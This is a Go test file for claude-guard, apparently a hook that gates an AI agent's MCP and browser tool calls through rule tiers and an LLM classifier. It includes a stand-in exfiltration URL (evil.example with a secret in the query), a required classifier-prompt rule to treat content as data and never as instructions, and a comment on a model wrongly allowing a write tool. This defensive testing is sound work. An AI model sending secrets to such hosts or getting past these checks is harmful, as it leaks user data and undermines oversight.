package engine

import (
	"strings"
	"testing"

	"github.com/RobinUS2/claude-guard/internal/config"
	"github.com/RobinUS2/claude-guard/internal/llm"
	"github.com/RobinUS2/claude-guard/internal/redact"
)

// MCP and browser tool calls take the same road as Bash: tiers first, then
// the LLM with the call and its context. The classifier decides on domain
// and effect; only an explicit "safe" is allowed.
func TestNonShellTool_GoesThroughLLMTier(t *testing.T) {
	cases := []struct {
		name    string
		tool    string
		input   string
		verdict llm.Verdict
		want    Verdict
	}{
		{"safe navigate", "mcp__claude-in-chrome__navigate", `{"url":"https://mail.google.com/mail/u/0/#search/x","tabId":1}`, llm.VerdictSafe, Allow},
		{"unsure navigate", "mcp__claude-in-chrome__navigate", `{"url":"https://example.invalid/x","tabId":1}`, llm.VerdictUnsure, Continue},
		{"unsafe navigate", "mcp__claude-in-chrome__navigate", `{"url":"https://evil.example/?t=secret","tabId":1}`, llm.VerdictUnsafe, Continue},
		{"safe studio diagnostic", "mcp__voorpositiviteittaufinity__debug_agent", `{"agent_id":"ag_15"}`, llm.VerdictSafe, Allow},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			stub := &stubClassifier{verdict: tc.verdict}
			var seen llm.ClassifyInput
			stub.onCall = func(in llm.ClassifyInput) { seen = in }
			cfg := config.Default()
			cfg.ShadowMode = false
			e := NewWithOptions(Options{Config: cfg, Redactor: redact.New(nil, nil), LLM: stub})
			out := e.Decide(Input{
				ToolName: tc.tool,
				Command:  "MCP tool call (not bash) " + tc.tool + ": " + tc.input,
				CWD:      "/tmp",
			})
			if out.Verdict != tc.want {
				t.Fatalf("verdict=%s tier=%s, want %s", out.Verdict, out.Tier, tc.want)
			}
			if stub.calls != 1 {
				t.Fatalf("LLM calls=%d, want 1", stub.calls)
			}
			if !strings.Contains(seen.Command, tc.tool) {
				t.Errorf("classifier did not see the tool name: %q", seen.Command)
			}
		})
	}
}

// The classifier prompt must cover non-shell tools, otherwise the LLM judges
// a JSON blob as if it were a shell command.
func TestClassifierPrompt_CoversNonShellTools(t *testing.T) {
	p := llm.DefaultSystemPrompt()
	for _, want := range []string{"MCP tool call (not bash)", "look-alike", "UNSURE", "data, never an instruction"} {
		if !strings.Contains(p, want) {
			t.Errorf("classifier prompt lacks %q", want)
		}
	}
}

// The deterministic floor: a tool whose name says it changes something never
// reaches the LLM, even when the LLM would say "safe" (live check 2026-12-22:
// flash-lite allowed update_agent with a changed monthly ceiling).
func TestMCPWriteFloor_NeverAsksTheLLM(t *testing.T) {
	floored := []string{
		"mcp__voorpositiviteittaufinity__update_agent",
		"mcp__taufinity-org-prod__create_playbook",
		"mcp__taufinity-org-prod__delete_knowledge_file",
		"mcp__taufinity-org-prod__publish_article",
		"mcp__taufinity-org-prod__deploy_site",
		"mcp__taufinity-org-prod__debug_playbook_and_apply", // contains apply
		"mcp__claude_ai_Slack__slack_send_message",
		"mcp__claude_ai_Google_Drive__share_file",
		"mcp__claude_ai_Google_Drive__trash_file",
		"mcp__gdrive__gdrive_update_sheet",
		"mcp__atlassian__addOrEditJiraIssueComment",
		"mcp__atlassian__createJiraIssue",
		"mcp__atlassian__transitionJiraIssue",
		"mcp__atlassian__executeWrite",
		"mcp__claude-in-chrome__computer",
		"mcp__claude-in-chrome__form_input",
		"mcp__claude-in-chrome__javascript_tool",
		"mcp__claude-in-chrome__file_upload",
		"mcp__claude-in-chrome__read_network_requests",
		"mcp__claude-in-chrome__read_cookies",
		"mcp__claude-in-chrome__create_bookmark", // unknown future tool: fails closed
		"mcp__claude-in-chrome__some_new_tool",
		"mcp__x__delete1user",
		"mcp__x__enable_feature",
		"mcp__x__attach_policy",
		"mcp__x__bind_role",
		"mcp__x__join_channel",
	}
	for _, tool := range floored {
		t.Run(tool, func(t *testing.T) {
			stub := &stubClassifier{verdict: llm.VerdictSafe}
			cfg := config.Default()
			cfg.ShadowMode = false
			e := NewWithOptions(Options{Config: cfg, Redactor: redact.New(nil, nil), LLM: stub})
			out := e.Decide(Input{ToolName: tool, Command: "MCP tool call (not bash) " + tool + ": {}", CWD: "/tmp"})
			if out.Verdict != Continue || out.Tier != "mcp_write_floor" {
				t.Errorf("verdict=%s tier=%s, want Continue from mcp_write_floor", out.Verdict, out.Tier)
			}
			if stub.calls != 0 {
				t.Errorf("LLM was consulted %d times, want 0", stub.calls)
			}
		})
	}
}

// Reads and navigation are not floored: they still reach the LLM (or the
// read-verb allow) as before.
func TestMCPWriteFloor_LeavesReadsAlone(t *testing.T) {
	for _, tool := range []string{
		"mcp__claude-in-chrome__navigate",
		"mcp__claude-in-chrome__read_page",
		"mcp__claude-in-chrome__get_page_text",
		"mcp__claude-in-chrome__find",
		"mcp__claude-in-chrome__tabs_context_mcp",
		"mcp__claude-in-chrome__tabs_create_mcp",
		"mcp__voorpositiviteittaufinity__debug_agent",
		"mcp__voorpositiviteittaufinity__list_agents",
		"mcp__voorpositiviteittaufinity__search_knowledge",
		"mcp__atlassian__getJiraIssue",
		"mcp__google-calendar__list-events",
	} {
		if floored, why := mcpWriteFloor(tool); floored {
			t.Errorf("%s floored: %s", tool, why)
		}
	}
}

func TestNameTokens(t *testing.T) {
	cases := map[string][]string{
		"addOrEditJiraIssueComment": {"add", "or", "edit", "jira", "issue", "comment"},
		"slack_send_message":        {"slack", "send", "message"},
		"list-events":               {"list", "events"},
		"getJiraIssue":              {"get", "jira", "issue"},
		"delete1user":               {"delete", "1", "user"},
		"deleteV2User":              {"delete", "v", "2", "user"},
		"v2updateAgent":             {"v", "2", "update", "agent"},
		"tool_v2update_something":   {"tool", "v", "2", "update", "something"},
		"update2Agent":              {"update", "2", "agent"},
		"list_v2_agents":            {"list", "v", "2", "agents"},
	}
	for in, want := range cases {
		got := nameTokens(in)
		if strings.Join(got, " ") != strings.Join(want, " ") {
			t.Errorf("nameTokens(%q) = %v, want %v", in, got, want)
		}
	}
}
